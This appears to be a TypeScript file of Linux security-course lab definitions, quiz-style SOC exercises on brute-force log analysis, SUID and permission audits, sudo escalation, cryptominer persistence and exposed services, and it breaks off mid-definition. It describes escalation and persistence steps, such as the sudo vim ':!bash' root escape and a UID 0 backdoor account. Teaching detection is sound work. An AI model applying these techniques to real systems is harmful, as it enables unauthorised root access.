// ================================================================
// SHADOWXLAB - Linux Security Course Lab Definitions
// Security-First Labs: Attack → Detect → Respond flow
// ================================================================

import { LabDefinition } from './LabEngine';

// Module 501: Linux Fundamentals for Security Teams
export const module501Labs: LabDefinition[] = [
  {
    id: 'lab-linux-501-filesystem-security',
    title: 'Linux Filesystem Security Map',
    description: 'Navigate the Linux filesystem as a SOC analyst. Identify security-critical directories, locate log files, and understand what attackers target on a Linux server.',
    moduleId: 501,
    difficulty: 'beginner',
    duration: 30,
    objectives: [
      'Navigate Linux filesystem with security awareness',
      'Identify critical directories attackers target',
      'Locate and preview security log files',
      'Use essential shell commands for investigation'
    ],
    prerequisites: [],
    passingScore: 70,
    tags: ['linux', 'filesystem', 'fundamentals', 'security'],
    steps: [
      {
        id: 0, phase: 'concept', title: 'Why Linux Matters in Security',
        instruction: 'Linux runs 96% of enterprise servers, most firewalls, all major SIEM platforms, and the majority of cloud infrastructure. As a SOC analyst, you WILL investigate Linux systems. Understanding the filesystem is your foundation.',
        learningOutcome: 'Understand why Linux skills are critical for SOC analysts',
        terminalOutput: [
          '[ENTERPRISE] Infrastructure breakdown:',
          '[ENTERPRISE] Web Servers: 14 (Ubuntu 22.04)',
          '[ENTERPRISE] Database Servers: 6 (CentOS 8)',
          '[ENTERPRISE] SIEM Platform: 2 (Linux-based)',
          '[ENTERPRISE] Firewalls: 4 (Linux kernel)',
          '[ENTERPRISE] Containers: 200+ (Alpine Linux)',
          '[ENTERPRISE] Total Linux systems: 226'
        ]
      },
      {
        id: 1, phase: 'tool_intro', title: 'Security-Critical Directories',
        instruction: 'These directories are your primary investigation targets:\n\n• /etc — System configuration (passwords, services, network)\n• /var/log — ALL log files (auth, syslog, application)\n• /tmp — Temporary files (attackers stage payloads here)\n• /proc — Live process information (memory, network)\n• /home — User directories (SSH keys, bash history)\n• /root — Root user home (most sensitive)\n• /usr/bin, /usr/sbin — System binaries (check for trojans)',
        learningOutcome: 'Know which directories matter for security investigations',
        terminalOutput: [
          '$ ls -la /etc/passwd /etc/shadow /var/log/auth.log',
          '-rw-r--r-- 1 root root  2847 Jan 15 /etc/passwd',
          '-rw-r----- 1 root shadow 1523 Jan 15 /etc/shadow',
          '-rw-r----- 1 syslog adm  45623 Feb 10 /var/log/auth.log'
        ]
      },
      {
        id: 2, phase: 'guided', title: 'Navigate to Log Directory',
        instruction: 'A SOC alert has fired on web server WEB-PROD-03. Your first action is to check the logs. Which directory contains Linux system logs?',
        validation: {
          type: 'select',
          options: [
            { id: 'varlog', label: '/var/log — System and application logs', isCorrect: true },
            { id: 'etc', label: '/etc — Configuration files', isCorrect: false, feedback: '/etc has configs, not logs.' },
            { id: 'tmp', label: '/tmp — Temporary files', isCorrect: false, feedback: '/tmp is for temp files, not persistent logs.' },
            { id: 'home', label: '/home — User directories', isCorrect: false, feedback: 'User home dirs, not system logs.' }
          ],
          feedback: {
            correct: 'Correct! /var/log is where Linux stores all system logs. This is your primary investigation directory.',
            incorrect: 'Linux system logs live in /var/log. Remember this — you will use it constantly.'
          }
        },
        learningOutcome: 'Locate the Linux log directory'
      },
      {
        id: 3, phase: 'hands_on', title: 'Identify the Authentication Log',
        instruction: 'You need to check for failed SSH login attempts. The server runs Ubuntu. Which log file records authentication events?\n\n• /var/log/syslog\n• /var/log/auth.log\n• /var/log/kern.log\n• /var/log/messages',
        validation: {
          type: 'select',
          options: [
            { id: 'auth', label: '/var/log/auth.log — Authentication events', isCorrect: true },
            { id: 'syslog', label: '/var/log/syslog — General system log', isCorrect: false },
            { id: 'kern', label: '/var/log/kern.log — Kernel messages', isCorrect: false },
            { id: 'messages', label: '/var/log/messages — General messages', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! auth.log (Debian/Ubuntu) or secure (RHEL/CentOS) records all authentication events — SSH logins, sudo usage, password changes.',
            incorrect: 'For authentication events on Ubuntu/Debian, check /var/log/auth.log. On RHEL/CentOS, it\'s /var/log/secure.'
          }
        },
        learningOutcome: 'Identify the correct log file for authentication investigation',
        consequence: {
          correct: { message: 'Auth log located', terminalOutput: ['$ tail -20 /var/log/auth.log', 'Feb 10 03:14:22 web-prod-03 sshd[4521]: Failed password for root from 185.220.101.45'] },
          incorrect: { message: 'Wrong log file — time wasted during investigation', riskScoreChange: 5 }
        }
      },
      {
        id: 4, phase: 'hands_on', title: 'Extract Failed Login Attempts',
        instruction: 'You see suspicious entries in auth.log. To count how many failed SSH attempts came from IP 185.220.101.45, which command would you use?\n\n• grep "Failed password" /var/log/auth.log | grep "185.220.101.45" | wc -l\n• cat /var/log/auth.log\n• find / -name "auth.log"\n• ls -la /var/log/',
        validation: {
          type: 'select',
          options: [
            { id: 'grep', label: 'grep "Failed password" auth.log | grep IP | wc -l', isCorrect: true },
            { id: 'cat', label: 'cat /var/log/auth.log', isCorrect: false, feedback: 'This dumps the entire file — thousands of lines. Not efficient.' },
            { id: 'find', label: 'find / -name "auth.log"', isCorrect: false, feedback: 'This finds the file location, doesn\'t analyze content.' },
            { id: 'ls', label: 'ls -la /var/log/', isCorrect: false, feedback: 'This lists files, doesn\'t search log content.' }
          ],
          feedback: {
            correct: 'Correct! grep + pipe + wc -l is the standard approach. Result: 847 failed attempts in 30 minutes. This is a brute force attack.',
            incorrect: 'Use grep to filter, pipe to chain commands, wc -l to count. This is essential Linux forensics.'
          }
        },
        learningOutcome: 'Use grep and pipes for security log analysis',
        consequence: {
          correct: { message: 'Brute force detected!', terminalOutput: ['$ grep "Failed password" /var/log/auth.log | grep "185.220.101.45" | wc -l', '847', '[ALERT] 847 failed SSH attempts in 30 minutes = BRUTE FORCE ATTACK'] },
          incorrect: { message: 'Inefficient analysis — attack continues', riskScoreChange: 5 }
        }
      },
      {
        id: 5, phase: 'hands_on', title: 'Check for Successful Login',
        instruction: 'You found 847 failed attempts. The critical question: Did any attempt SUCCEED?\n\nTo check for successful logins from the same IP:\ngrep "Accepted password" /var/log/auth.log | grep "185.220.101.45"\n\nResult: Feb 10 03:42:18 web-prod-03 sshd[4892]: Accepted password for admin from 185.220.101.45\n\nWhat does this mean?',
        validation: {
          type: 'select',
          options: [
            { id: 'compromised', label: 'Server is COMPROMISED — attacker gained access via brute force', isCorrect: true },
            { id: 'safe', label: 'Server is safe — the login might be legitimate', isCorrect: false },
            { id: 'fp', label: 'False positive — brute force rarely succeeds', isCorrect: false },
            { id: 'wait', label: 'Need more information before deciding', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! 847 failed attempts followed by a successful login from the SAME IP = confirmed brute force compromise. Escalate immediately.',
            incorrect: '847 failed attempts + 1 success from the same IP is a textbook brute force compromise. This is a critical incident.'
          }
        },
        learningOutcome: 'Correlate failed and successful authentication events',
        consequence: {
          correct: { message: 'Compromise confirmed — escalation initiated', terminalOutput: ['[CRITICAL] INCIDENT CONFIRMED', '[CRITICAL] Server: WEB-PROD-03', '[CRITICAL] Vector: SSH brute force → successful login', '[CRITICAL] Escalating to IR team'] },
          incorrect: { message: 'Missed active compromise — attacker still has access', riskScoreChange: 15 }
        }
      },
      {
        id: 6, phase: 'interpret', title: 'Build the Evidence Summary',
        instruction: 'Document your findings:\n\n• Attack Vector: SSH brute force\n• Source IP: 185.220.101.45\n• Failed Attempts: 847 in 30 minutes\n• Successful Login: admin@web-prod-03 at 03:42 IST\n• Impact: Root-level access to production web server\n\nThis evidence feeds directly into your SOC incident ticket.',
        learningOutcome: 'Document Linux security findings for SOC reporting',
        terminalOutput: [
          '[EVIDENCE] ==========================================',
          '[EVIDENCE] INCIDENT: SSH Brute Force Compromise',
          '[EVIDENCE] Target: WEB-PROD-03 (Production)',
          '[EVIDENCE] Source: 185.220.101.45 (Known malicious)',
          '[EVIDENCE] Timeline: 03:12 → 03:42 IST',
          '[EVIDENCE] Result: Successful admin login',
          '[EVIDENCE] MITRE: T1110.001 (Brute Force: Password Guessing)',
          '[EVIDENCE] =========================================='
        ]
      },
      {
        id: 7, phase: 'takeaway', title: 'Lab Complete — Linux Forensics Foundation',
        instruction: 'You just completed your first Linux security investigation.\n\nKEY LESSONS:\n✓ /var/log/auth.log records all authentication events\n✓ grep + pipes are your primary analysis tools\n✓ Always check: did the brute force SUCCEED?\n✓ 847 failed + 1 success = confirmed compromise\n✓ Linux investigation skills directly feed SOC operations\n\nThis pattern — brute force → successful login — is one of the most common attacks on Linux servers.',
        learningOutcome: 'Internalize Linux security investigation fundamentals',
        terminalOutput: [
          '[LAB] ==========================================',
          '[LAB] Lab Complete: Linux Filesystem Security Map',
          '[LAB] MITRE ATT&CK: T1110.001 → T1078 (Valid Accounts)',
          '[LAB] Skills: Log analysis, grep, authentication forensics',
          '[LAB] =========================================='
        ]
      }
    ]
  }
];

// Module 502: File Permissions & Ownership
export const module502Labs: LabDefinition[] = [
  {
    id: 'lab-linux-502-permission-audit',
    title: 'Permission Misconfiguration Hunt',
    description: 'Audit a Linux server for dangerous file permissions. Find SUID binaries, world-writable files, and exposed credentials that attackers exploit for privilege escalation.',
    moduleId: 502,
    difficulty: 'beginner',
    duration: 35,
    objectives: [
      'Read and interpret Linux file permissions',
      'Find dangerous SUID binaries',
      'Identify world-writable files',
      'Remediate permission misconfigurations'
    ],
    prerequisites: ['Module 501'],
    passingScore: 70,
    tags: ['linux', 'permissions', 'hardening', 'audit'],
    steps: [
      { id: 0, phase: 'concept', title: 'Permissions = Security',
        instruction: 'Every file on Linux has three sets of permissions (read/write/execute) for three identities (owner/group/others). A single misconfiguration — like a world-readable /etc/shadow or a SUID shell — can give an attacker root access.',
        learningOutcome: 'Understand permissions as a security control',
        terminalOutput: ['[SECURITY] Permission audit initiated on DB-PROD-01', '[SECURITY] Scanning for: SUID binaries, world-writable, exposed configs'] },
      { id: 1, phase: 'tool_intro', title: 'Reading Permission Strings',
        instruction: 'Permission string: -rwxr-xr-x\n\n• Position 1: File type (- = file, d = directory)\n• Positions 2-4: Owner (rwx = full access)\n• Positions 5-7: Group (r-x = read + execute)\n• Positions 8-10: Others (r-x = read + execute)\n\nThe dangerous ones:\n• -rwsrwxrwx = SUID + world-writable (critical!)\n• -rw-rw-rw- = World-writable file\n• ---s--x--x = SUID binary',
        learningOutcome: 'Decode Linux permission strings',
        terminalOutput: ['$ ls -la /usr/bin/passwd', '-rwsr-xr-x 1 root root 68208 /usr/bin/passwd', '(Notice the "s" — this is a SUID binary)'] },
      { id: 2, phase: 'hands_on', title: 'Find SUID Binaries',
        instruction: 'SUID binaries run with the owner\'s permissions (often root), regardless of who executes them. Attackers abuse SUID binaries for privilege escalation.\n\nCommand: find / -perm -4000 -type f 2>/dev/null\n\nResults show a suspicious SUID binary: /tmp/.hidden/shell\n\nIs this legitimate?',
        validation: {
          type: 'select',
          options: [
            { id: 'malicious', label: 'MALICIOUS — SUID binary in /tmp is never legitimate', isCorrect: true },
            { id: 'normal', label: 'Normal — some binaries need SUID', isCorrect: false },
            { id: 'check', label: 'Need to check the file first', isCorrect: false },
            { id: 'ignore', label: 'Low priority — focus on other things', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Legitimate SUID binaries live in /usr/bin or /usr/sbin, NEVER in /tmp. A SUID binary in /tmp/.hidden/ is almost certainly a backdoor.',
            incorrect: 'A SUID binary in /tmp (especially in a hidden directory) is a massive red flag. This is likely an attacker\'s privilege escalation tool.'
          }
        },
        learningOutcome: 'Identify malicious SUID binaries',
        consequence: {
          correct: { message: 'Backdoor identified!', terminalOutput: ['[CRITICAL] SUID backdoor found: /tmp/.hidden/shell', '[CRITICAL] Owner: root | Permissions: -rwsr-xr-x', '[CRITICAL] This allows any user to get a root shell'] },
          incorrect: { message: 'Missed SUID backdoor — attacker retains root access', riskScoreChange: 15 }
        }
      },
      { id: 3, phase: 'hands_on', title: 'World-Writable Files',
        instruction: 'World-writable files can be modified by ANY user. Find them:\n\nfind / -perm -o+w -type f 2>/dev/null\n\nResults include: /etc/cron.d/backup-job\n\nA world-writable cron job owned by root means:',
        validation: {
          type: 'select',
          options: [
            { id: 'escalation', label: 'Any user can modify it to execute commands as root', isCorrect: true },
            { id: 'harmless', label: 'It only affects backup operations', isCorrect: false },
            { id: 'readonly', label: 'Cron jobs are read-only by default', isCorrect: false },
            { id: 'container', label: 'This only matters in containers', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! A world-writable root cron job = instant privilege escalation. Any user can inject commands that root will execute.',
            incorrect: 'Root-owned cron jobs execute as root. If anyone can modify the job, anyone can run commands as root.'
          }
        },
        learningOutcome: 'Understand world-writable file risks',
        consequence: {
          correct: { message: 'Privilege escalation path identified', terminalOutput: ['[VULN] World-writable root cron: /etc/cron.d/backup-job', '[VULN] Impact: Any local user → root via cron injection'] },
          incorrect: { message: 'Missed escalation vector', riskScoreChange: 10 }
        }
      },
      { id: 4, phase: 'hands_on', title: 'Fix the Permissions',
        instruction: 'You found two issues:\n1. SUID backdoor: /tmp/.hidden/shell\n2. World-writable cron: /etc/cron.d/backup-job\n\nWhat is the correct remediation order?',
        validation: {
          type: 'select',
          options: [
            { id: 'remove_fix', label: 'Remove the backdoor, then fix cron permissions to 644', isCorrect: true },
            { id: 'fix_first', label: 'Fix cron first, then investigate backdoor', isCorrect: false },
            { id: 'chmod', label: 'chmod 777 both files', isCorrect: false },
            { id: 'reboot', label: 'Reboot the server', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Remove the active threat first (backdoor), then fix the vulnerability (world-writable cron). chmod 644 = owner read/write, group/others read-only.',
            incorrect: 'Prioritize: eliminate the active threat (backdoor) first, then fix the vulnerability.'
          }
        },
        learningOutcome: 'Apply correct remediation for permission issues'
      },
      { id: 5, phase: 'interpret', title: 'Compliance Impact',
        instruction: 'CIS Linux Benchmark requires:\n• No unauthorized SUID/SGID binaries\n• No world-writable system files\n• /etc/shadow permissions: 640 or more restrictive\n\nYour findings represent CIS benchmark failures that would be flagged in any compliance audit.',
        learningOutcome: 'Connect permission issues to compliance frameworks',
        terminalOutput: ['[COMPLIANCE] CIS Benchmark Failures:', '[COMPLIANCE] 6.1.13 - Unauthorized SUID binary found', '[COMPLIANCE] 6.1.10 - World-writable file in /etc', '[COMPLIANCE] Status: NON-COMPLIANT'] },
      { id: 6, phase: 'takeaway', title: 'Lab Complete — Permission Security',
        instruction: 'KEY LESSONS:\n✓ SUID binaries in /tmp or hidden dirs = backdoors\n✓ World-writable root-owned files = privilege escalation\n✓ find -perm is your primary permission audit tool\n✓ Permission issues directly impact compliance\n✓ Always remove threats before fixing vulnerabilities',
        learningOutcome: 'Internalize Linux permission security fundamentals',
        terminalOutput: ['[LAB] Lab Complete: Permission Misconfiguration Hunt', '[LAB] MITRE: T1548.001 (SUID/SGID Abuse)', '[LAB] Skills: Permission analysis, SUID audit, remediation'] }
    ]
  }
];

// Module 503: Users, Groups & Privilege Escalation
export const module503Labs: LabDefinition[] = [
  {
    id: 'lab-linux-503-privesc-detection',
    title: 'Privilege Escalation Detection',
    description: 'Analyze a compromised server where an attacker escalated from a regular user to root. Trace the escalation path through sudo misconfiguration and detect the evidence in logs.',
    moduleId: 503,
    difficulty: 'intermediate',
    duration: 40,
    objectives: [
      'Analyze /etc/passwd and /etc/shadow for anomalies',
      'Identify dangerous sudo configurations',
      'Detect privilege escalation in auth logs',
      'Trace attacker movement from user to root'
    ],
    prerequisites: ['Module 501', 'Module 502'],
    passingScore: 70,
    tags: ['linux', 'privilege-escalation', 'sudo', 'detection'],
    steps: [
      { id: 0, phase: 'concept', title: 'The Privilege Escalation Problem',
        instruction: 'Attackers who gain initial access usually land as a low-privilege user. Their next goal: become root. Sudo misconfigurations are the #1 path. A single line in /etc/sudoers like "webuser ALL=(ALL) NOPASSWD: ALL" gives full root access without a password.',
        learningOutcome: 'Understand privilege escalation as an attack phase',
        terminalOutput: ['[ALERT] Suspicious sudo usage detected on APP-SERVER-02', '[ALERT] User: webuser executed /bin/bash as root', '[ALERT] Time: 04:15 IST | Source: Local'] },
      { id: 1, phase: 'hands_on', title: 'Audit the Sudoers File',
        instruction: 'Review the sudoers configuration:\n\n# /etc/sudoers (excerpt)\nroot ALL=(ALL:ALL) ALL\nwebuser ALL=(ALL) NOPASSWD: /usr/bin/vim\nbackup ALL=(ALL) NOPASSWD: /bin/tar\n\nWhich entry is most dangerous?',
        validation: {
          type: 'select',
          options: [
            { id: 'vim', label: 'webuser can run vim as root — vim has shell escape', isCorrect: true },
            { id: 'tar', label: 'backup can run tar as root', isCorrect: false, feedback: 'Dangerous but tar shell escape is less direct than vim.' },
            { id: 'root', label: 'root ALL=(ALL:ALL) ALL is overpermissive', isCorrect: false, feedback: 'This is standard for root.' },
            { id: 'none', label: 'All entries look normal', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! vim has a built-in shell escape (:!bash). NOPASSWD vim as root = instant root shell. Command: sudo vim → :!bash → root shell.',
            incorrect: 'vim can spawn a shell with :!bash. With NOPASSWD sudo access to vim, any user gets instant root.'
          }
        },
        learningOutcome: 'Identify dangerous sudo configurations',
        consequence: {
          correct: { message: 'Escalation vector identified', terminalOutput: ['[ANALYSIS] sudo vim → :!bash → root shell', '[ANALYSIS] This is GTFOBins technique for vim', '[ANALYSIS] webuser had passwordless root access'] },
          incorrect: { message: 'Missed critical escalation path', riskScoreChange: 10 }
        }
      },
      { id: 2, phase: 'hands_on', title: 'Find the Evidence in Logs',
        instruction: 'Check auth.log for evidence of the escalation:\n\nFeb 10 04:12:18 app-server-02 sudo: webuser : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/vim /etc/shadow\nFeb 10 04:15:33 app-server-02 sudo: webuser : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/bin/bash\n\nWhat does the second entry reveal?',
        validation: {
          type: 'select',
          options: [
            { id: 'shell', label: 'Attacker used vim to escape to a root bash shell', isCorrect: true },
            { id: 'normal', label: 'Normal sudo usage', isCorrect: false },
            { id: 'script', label: 'Automated backup script', isCorrect: false },
            { id: 'admin', label: 'Admin performing maintenance', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! The progression: sudo vim /etc/shadow → spawned /bin/bash as root. The PWD changed from /tmp to /root — confirming root shell access.',
            incorrect: 'Look at the command progression: vim then bash. The working directory changed from /tmp to /root. This is shell escape.'
          }
        },
        learningOutcome: 'Trace privilege escalation in system logs'
      },
      { id: 3, phase: 'hands_on', title: 'Check for Persistence',
        instruction: 'The attacker had root access. Check for persistence:\n\n$ grep "webuser" /etc/passwd\nwebuser:x:1001:1001::/home/webuser:/bin/bash\n\n$ grep ":0:" /etc/passwd\nroot:x:0:0:root:/root:/bin/bash\nbackdoor:x:0:0::/root:/bin/bash\n\nWhat did the attacker do?',
        validation: {
          type: 'select',
          options: [
            { id: 'uid0', label: 'Created a backdoor account with UID 0 (root equivalent)', isCorrect: true },
            { id: 'nothing', label: 'No persistence found', isCorrect: false },
            { id: 'webuser', label: 'Modified webuser account', isCorrect: false },
            { id: 'disabled', label: 'Disabled root account', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! UID 0 = root. The "backdoor" account has UID 0, meaning it has full root privileges. This is a classic persistence technique.',
            incorrect: 'Any account with UID 0 has root privileges. The attacker created a second root-level account for persistent access.'
          }
        },
        learningOutcome: 'Detect backdoor accounts in /etc/passwd',
        consequence: {
          correct: { message: 'Backdoor account detected', terminalOutput: ['[CRITICAL] UID 0 backdoor: "backdoor" account', '[CRITICAL] Created: Feb 10 04:16 IST', '[CRITICAL] This provides persistent root access'] },
          incorrect: { message: 'Missed persistence mechanism — attacker retains access', riskScoreChange: 15 }
        }
      },
      { id: 4, phase: 'interpret', title: 'Complete Attack Chain',
        instruction: 'Attack reconstruction:\n\n1. Initial access: webuser account (likely via web application vulnerability)\n2. Privilege escalation: sudo vim → :!bash → root shell\n3. Persistence: Created "backdoor" account with UID 0\n4. Objective: Read /etc/shadow (password hashes for offline cracking)\n\nMITRE ATT&CK: T1548.003 → T1136.001 → T1003.008',
        learningOutcome: 'Reconstruct a complete privilege escalation attack chain',
        terminalOutput: ['[FORENSICS] Attack Chain Reconstruction:', '[FORENSICS] 04:12 - sudo vim /etc/shadow (initial escalation)', '[FORENSICS] 04:15 - root shell obtained', '[FORENSICS] 04:16 - Backdoor account created', '[FORENSICS] 04:18 - /etc/shadow copied to /tmp/.hashes'] },
      { id: 5, phase: 'takeaway', title: 'Lab Complete — Privilege Escalation Detection',
        instruction: 'KEY LESSONS:\n✓ NOPASSWD sudo to editors (vim, nano) = root shell\n✓ Check GTFOBins for exploitable NOPASSWD commands\n✓ UID 0 accounts in /etc/passwd = backdoor\n✓ Auth.log records all sudo commands with full context\n✓ Look for the full chain: access → escalation → persistence',
        learningOutcome: 'Master privilege escalation detection on Linux',
        terminalOutput: ['[LAB] Lab Complete: Privilege Escalation Detection', '[LAB] MITRE: T1548.003 + T1136.001 + T1003.008', '[LAB] Skills: Sudo audit, log analysis, persistence detection'] }
    ]
  }
];

// Module 504: Processes & Services
export const module504Labs: LabDefinition[] = [
  {
    id: 'lab-linux-504-process-hunt',
    title: 'Suspicious Process Investigation',
    description: 'Investigate a Linux server with suspected cryptominer infection. Use process analysis to identify malicious activity, trace its origin, and eliminate the threat.',
    moduleId: 504,
    difficulty: 'intermediate',
    duration: 35,
    objectives: ['Identify suspicious processes using ps and top', 'Trace process parent-child relationships', 'Detect persistence via cron and systemd', 'Terminate and prevent malicious processes'],
    prerequisites: ['Module 501', 'Module 503'],
    passingScore: 70,
    tags: ['linux', 'processes', 'cryptominer', 'investigation'],
    steps: [
      { id: 0, phase: 'concept', title: 'Process Analysis for SOC',
        instruction: 'Every running process tells a story. Legitimate processes have known parents, expected resource usage, and documented purposes. Malicious processes often have: unusual names, high CPU/memory, strange parent processes, and connections to suspicious IPs.',
        learningOutcome: 'Understand process analysis as a detection technique',
        terminalOutput: ['[ALERT] High CPU usage detected on DB-PROD-01', '[ALERT] Process: kworker_update (99.8% CPU)', '[ALERT] Duration: Running for 6 hours', '[ALERT] Not a known system process'] },
      { id: 1, phase: 'hands_on', title: 'Identify the Suspicious Process',
        instruction: 'Process listing shows:\n\nPID   USER  %CPU  COMMAND\n1     root  0.0   /sbin/init\n4521  www   99.8  /tmp/.cache/kworker_update\n4522  www   0.1   /tmp/.cache/config.json\n\nWhat makes PID 4521 suspicious?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'tmp', label: 'Running from /tmp hidden directory', isCorrect: true },
            { id: 'cpu', label: '99.8% CPU — abnormal resource consumption', isCorrect: true },
            { id: 'name', label: 'Name mimics kernel process (kworker)', isCorrect: true },
            { id: 'user', label: 'Running as www user', isCorrect: false }
          ],
          feedback: {
            correct: 'All three are red flags. Running from /tmp, extreme CPU usage, and mimicking kernel process names are classic cryptominer indicators.',
            incorrect: 'Look for: unusual location (/tmp), abnormal resources (99.8% CPU), and deceptive naming (mimicking kworker).'
          }
        },
        learningOutcome: 'Identify cryptominer indicators in process listings' },
      { id: 2, phase: 'hands_on', title: 'Find the Persistence',
        instruction: 'The cryptominer keeps restarting after you kill it. Check cron:\n\n$ crontab -l -u www\n*/5 * * * * /tmp/.cache/kworker_update -c /tmp/.cache/config.json\n\nAnd systemd:\n$ find /etc/systemd -name "*.service" -newer /etc/hostname\n/etc/systemd/system/kworker-update.service\n\nHow many persistence mechanisms exist?',
        validation: {
          type: 'select',
          options: [
            { id: 'two', label: 'Two: cron job + systemd service', isCorrect: true },
            { id: 'one', label: 'One: just the cron job', isCorrect: false },
            { id: 'three', label: 'Three: cron + systemd + init', isCorrect: false },
            { id: 'none', label: 'None — it runs from memory', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Two persistence mechanisms: cron restarts every 5 minutes, systemd service auto-restarts on failure. Both must be removed.',
            incorrect: 'Check both cron AND systemd. Sophisticated attackers use multiple persistence methods.'
          }
        },
        learningOutcome: 'Detect multiple persistence mechanisms',
        consequence: {
          correct: { message: 'Both persistence mechanisms found', terminalOutput: ['[FOUND] Cron: */5 * * * * kworker_update', '[FOUND] Systemd: kworker-update.service (Restart=always)'] },
          incorrect: { message: 'Incomplete cleanup — miner will restart', riskScoreChange: 10 }
        }
      },
      { id: 3, phase: 'hands_on', title: 'Eliminate the Threat',
        instruction: 'Complete cleanup order:\n\n1. Kill the process\n2. Remove cron job\n3. Disable and remove systemd service\n4. Delete the binary\n5. Check for network connections\n\nWhat command kills the process immediately?',
        validation: {
          type: 'select',
          options: [
            { id: 'kill9', label: 'kill -9 4521 (SIGKILL — cannot be caught)', isCorrect: true },
            { id: 'kill15', label: 'kill 4521 (SIGTERM — can be caught)', isCorrect: false, feedback: 'Malware often catches SIGTERM. Use SIGKILL (-9).' },
            { id: 'stop', label: 'systemctl stop kworker-update', isCorrect: false, feedback: 'Good for the service, but kill the running process first.' },
            { id: 'reboot', label: 'Reboot the server', isCorrect: false, feedback: 'Persistence mechanisms will restart it. Clean up first.' }
          ],
          feedback: {
            correct: 'Correct! kill -9 sends SIGKILL which cannot be caught or ignored. Then remove all persistence before the cron/systemd restarts it.',
            incorrect: 'Use kill -9 (SIGKILL) for malware. SIGTERM can be caught and ignored by the process.'
          }
        },
        learningOutcome: 'Execute proper malware cleanup on Linux' },
      { id: 4, phase: 'takeaway', title: 'Lab Complete — Process Investigation',
        instruction: 'KEY LESSONS:\n✓ Processes in /tmp with high CPU = likely cryptominer\n✓ Name mimicking (kworker) is a common evasion technique\n✓ Always check BOTH cron AND systemd for persistence\n✓ Use kill -9 for malware, then remove persistence\n✓ Document the full cleanup for incident report',
        learningOutcome: 'Master process-based threat detection and response',
        terminalOutput: ['[LAB] Lab Complete: Suspicious Process Investigation', '[LAB] MITRE: T1496 (Resource Hijacking) + T1053 (Scheduled Task)', '[LAB] Skills: Process analysis, persistence detection, cleanup'] }
    ]
  }
];

// Module 505-510: Stub labs for remaining modules
export const module505Labs: LabDefinition[] = [
  {
    id: 'lab-linux-505-network-exposure',
    title: 'Network Exposure Assessment',
    description: 'Audit a Linux server for network exposure. Find open ports, analyze firewall rules, and detect unauthorized outbound connections that indicate compromise.',
    moduleId: 505, difficulty: 'intermediate', duration: 40,
    objectives: ['Identify listening services', 'Audit firewall rules', 'Detect C2 connections', 'Apply network lockdown'],
    prerequisites: ['Module 501'], passingScore: 70,
    tags: ['linux', 'networking', 'firewall', 'detection'],
    steps: [
      { id: 0, phase: 'concept', title: 'Network Exposure = Attack Surface',
        instruction: 'Every open port is an invitation. Linux servers often run services that are not needed in production — each one is an attack vector. Your job: find what\'s exposed, determine if it should be, and lock down the rest.',
        learningOutcome: 'Understand network exposure as attack surface',
        terminalOutput: ['[SCAN] Scanning APP-SERVER-01 for listening services...', '[SCAN] Found 12 listening ports', '[SCAN] Expected: 3 (SSH, HTTP, HTTPS)', '[SCAN] ALERT: 9 unexpected services exposed'] },
      { id: 1, phase: 'hands_on', title: 'Discover Listening Services',
        instruction: 'ss -tlnp output:\n\nState  Local Address:Port  Process\nLISTEN 0.0.0.0:22         sshd\nLISTEN 0.0.0.0:80         nginx\nLISTEN 0.0.0.0:443        nginx\nLISTEN 0.0.0.0:3306       mysqld\nLISTEN 0.0.0.0:6379       redis-server\nLISTEN 0.0.0.0:8080       python3\n\nWhich service is MOST dangerous with 0.0.0.0 binding?',
        validation: {
          type: 'select',
          options: [
            { id: 'redis', label: 'Redis (6379) — No authentication by default, can execute commands', isCorrect: true },
            { id: 'mysql', label: 'MySQL (3306) — Database exposed', isCorrect: false, feedback: 'Dangerous but usually has auth. Redis is worse.' },
            { id: 'python', label: 'Python (8080) — Unknown application', isCorrect: false, feedback: 'Suspicious but Redis with no auth is more critical.' },
            { id: 'ssh', label: 'SSH (22) — Remote access', isCorrect: false, feedback: 'SSH is expected and authenticated.' }
          ],
          feedback: {
            correct: 'Correct! Redis bound to 0.0.0.0 with no authentication is a critical vulnerability. Attackers can write SSH keys, execute commands, and gain full server access.',
            incorrect: 'Redis with no auth exposed to the network allows remote command execution. This is consistently one of the most exploited misconfigurations.'
          }
        },
        learningOutcome: 'Prioritize network exposure by risk',
        consequence: {
          correct: { message: 'Critical exposure identified', terminalOutput: ['[CRITICAL] Redis 6379 bound to 0.0.0.0 — NO AUTH', '[CRITICAL] CVE potential: Remote code execution', '[CRITICAL] Immediate remediation required'] },
          incorrect: { message: 'Missed critical exposure', riskScoreChange: 15 }
        }
      },
      { id: 2, phase: 'hands_on', title: 'Detect Unauthorized Connections',
        instruction: 'Check active outbound connections:\n\nss -tnp | grep ESTAB\n\nnginx  → 93.184.216.34:443 (CDN - normal)\nredis  → 45.33.32.156:4444 (??)\npython → 185.220.101.45:8443 (??)\n\nWhich connection is most concerning?',
        validation: {
          type: 'select',
          options: [
            { id: 'python', label: 'Python → 185.220.101.45:8443 — Known Tor exit node, likely C2', isCorrect: true },
            { id: 'redis', label: 'Redis → 45.33.32.156:4444 — Suspicious port', isCorrect: false, feedback: 'Suspicious but 185.220.x is a known malicious range.' },
            { id: 'nginx', label: 'Nginx → CDN — Could be data exfiltration', isCorrect: false },
            { id: 'all', label: 'All connections look normal', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! 185.220.101.x is a known Tor exit node range. Python connecting to port 8443 on a Tor node = likely command and control (C2) communication.',
            incorrect: 'Check threat intelligence feeds. 185.220.101.x is a well-known malicious IP range associated with Tor exit nodes.'
          }
        },
        learningOutcome: 'Detect C2 connections in network analysis' },
      { id: 3, phase: 'takeaway', title: 'Lab Complete',
        instruction: 'KEY LESSONS:\n✓ ss -tlnp shows all listening services and their exposure\n✓ 0.0.0.0 binding = exposed to ALL networks\n✓ Redis without auth = remote code execution\n✓ Check outbound connections for C2 indicators\n✓ Known bad IP ranges are critical detection signals',
        learningOutcome: 'Master Linux network security assessment',
